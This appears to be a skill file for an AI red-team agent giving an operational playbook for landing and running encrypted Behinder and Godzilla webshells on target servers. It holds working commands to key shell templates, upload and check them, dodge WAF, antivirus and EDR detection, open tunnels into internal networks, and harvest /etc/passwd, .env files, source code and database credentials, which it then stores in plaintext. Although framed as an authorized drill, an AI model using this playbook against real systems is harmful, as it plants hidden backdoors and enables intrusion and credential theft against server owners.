---
name: webshell-toolkit
description: "Startup and usage of Behinder / Godzilla / AntSword for uploading and managing WebShells, maintaining access, and operating the target server"
whenToUse: When an upload point / file write / command execution is already available and a WebShell must be landed and operated
role: exploit
enabled: true
---

# WebShell Toolkit (Ready to Use)

Directory `$DSH_HOME/redteam/toolkit/`, Java 25 installed.

## Iron Rule: Land Only Behinder / Godzilla Shells (Encrypted Shells)

**The user connects to this entry point directly from the console with the Behinder/Godzilla client**, therefore:
- **By default, land only encrypted Behinder or Godzilla shells**, and record `shell_type` + `pass_key` in the store (`redteam_webshell_add`).
- **One-line shells (`?cmd=`) / self-built shells / in-memory shells do not count as deliverables**: the user cannot connect and cannot operate interactively. They are usable only as a **temporary relay** (for example, solely to deliver the real shell or to build a tunnel), and the note must state "temporary relay, not a deliverable entry point".
- Generating a Godzilla shell in the GUI requires a person present; **prefer the "generate a Behinder shell without a GUI" method below**, which produces a deliverable shell with a single command.

## Generating a Behinder Shell Without a GUI (recommended, scriptable)

A Behinder shell is simply a key written into a template: key = `md5(connection password)[:16]`. The repository ships templates:
`$DSH_HOME/redteam/toolkit/Behinder/server/{shell.jsp,shell.jspx,shell_java9.jsp,shell.php,shell.aspx,shell.ashx,shell.asp}`

```bash
TK=$DSH_HOME/redteam/toolkit
PASS='Rt@2026#xz'                       # Connection password (generate randomly; do not use rebeyond)
KEY=$(printf '%s' "$PASS" | md5sum | cut -c1-16)   # Behinder requires the first 16 chars of the 32-char md5
# JSP: replace the key in the template
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.jsp > /tmp/rt-shell.jsp
# PHP: same (template variable name $key)
sed "s/e45e329feb5d925b/$KEY/" $TK/Behinder/server/shell.php > /tmp/rt-shell.php
echo "Connection password $PASS | key $KEY"      # Record both in runs/ and redteam_webshell_add
```

- The default key `e45e329feb5d925b` = `md5("rebeyond")[:16]` (that is what the template comment means) — **always replace it with your own password**; using the default password is equivalent to handing the shell to the defenders.
- If the target has a WAF/AV, use the unicode-escaped variant `shell_uni.jsp`: the key is escaped too, so it must be replaced character by character as `\\u00xx` (python can generate it).
- Verified: all seven templates `shell.jsp / shell.jspx / shell_java9.jsp / shell.php / shell.aspx / shell.ashx / shell.asp` accept the key through the single `sed` line above.

Godzilla shell (when a GUI is needed):
```bash
DISPLAY=:10.0 java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar
# Manage → Generate: payload java/jsp, encryptor Java_AES_BASE64, random password and key → upload after generation
```

## After Upload, Always Verify "Can the User Connect?"
1. `curl -s -o /dev/null -w '%{http_code}' "https://target/upload/x.jsp"` → expect 200 (**do not test with a `cmd` parameter over GET**; Behinder/Godzilla shells do not respond to plaintext commands).
2. Create a new connection (URL + connection password) in the Behinder or Godzilla GUI and click "Test connection" → it only counts as success if it passes; once it passes, run `id/whoami` in the virtual terminal.
3. Record everything in the store: `url`, `shell_type=behinder|godzilla`, `pass_key=connection password`, `privilege`, `secret_ref` (evidence file); then **immediately build a suo5 tunnel** (skill `suo5-tunnel`).

## Tool Overview

| Tool | Startup command | Notes |
|---|---|---|
| Behinder v4.1 | `java -jar $DSH_HOME/redteam/toolkit/Behinder/Behinder.jar` | AES-encrypted traffic, JSP/PHP/ASPX |
| Godzilla v4.0.1 | `java -jar $DSH_HOME/redteam/toolkit/Godzilla/godzilla.jar` | Supports fully encrypted JSP/PHP/ASPX payloads |
| AntSword | `$DSH_HOME/redteam/toolkit/AntSword/AntSword-Loader-v4.0.3-linux-x64/AntSword` | On first launch, select the source directory `antSword-2.1.16` |
| suo5 tunnel | `./suo5-linux-amd64` | See skill `suo5-tunnel` |

## Typical Flow (authorized drill)
1. **Identify a write point**: upload vulnerability / arbitrary file write / admin plugin upload / template write / database file write (`INTO OUTFILE`).
2. **Generate the payload**: choose JSP/JSPX/PHP/ASPX for the target's language (see "Generating a Behinder Shell Without a GUI" above); generate the password randomly and record it in `runs/`.
3. **Upload and access**: confirm a 200 response with `curl -s "https://target.example.com/upload/x.jsp"`; do not place the shell at an obvious path (e.g. `/shell.jsp`) — use a random filename styled like the static assets.
4. **Connection management**: add the URL + password in the tool and test the connection; on success, run commands in the "virtual terminal".
5. **Maintain and exploit**:
   - Collect `id/whoami/hostname/uname -a`, system accounts, intranet IPs, and routes.
   - **Immediately open a tunnel into the intranet with suo5** (skill `suo5-tunnel`; this is the standard channel for breaking into an intranet).
   - Harvest sensitive files: `/etc/passwd`, configuration, `.env`, source code, database connection strings → save under `runs/`.
6. **Store recording**:
   - `redteam_webshell_add` (url / **shell_type** / **pass_key** / privilege / secret_ref)
   - `redteam_access_add` (host/account/method webshell/privilege/session reference)
   - `redteam_vuln_update` to mark the entry vulnerability as `exploited`
   - `redteam_http_evidence_add` to save the upload request and the shell access request
   - `redteam_chain_add` (stage=exploit/access)

## Command Execution (only for a temporary relay)
If you only need one-off command execution, use the existing RCE or tunnel directly; there is no need to land a one-line shell:
```bash
# Example: execute through a temporary one-line shell by passing a parameter (delete after use; not a deliverable entry point)
curl -s "https://target.example.com/upload/x.jsp?cmd=id"
# Behinder/Godzilla are GUI tools; on the command line, a suo5 tunnel + ordinary tools is easier
```

## Notes
- Upload generated shells only to **the target of this authorized drill**; clean up afterwards as needed (delete files, restore the original state).
- The tool GUIs require a graphical session (`DISPLAY=:10.0` is available).
- Record credentials with `redteam_credential_add`: **write plaintext into `secret_value`** (the panel displays it directly, which makes reuse convenient), while writing an evidence file under `runs/` and referencing it in `secret_ref`. The asset DB is local only; never take the DB or exported contents off the machine.
- The target may run EDR/AV: test whether the shell is alive first so repeated landings do not trigger alerts; if landing fails, switch the language/encoding (JSP→JSPX→PHP) or the upload point.
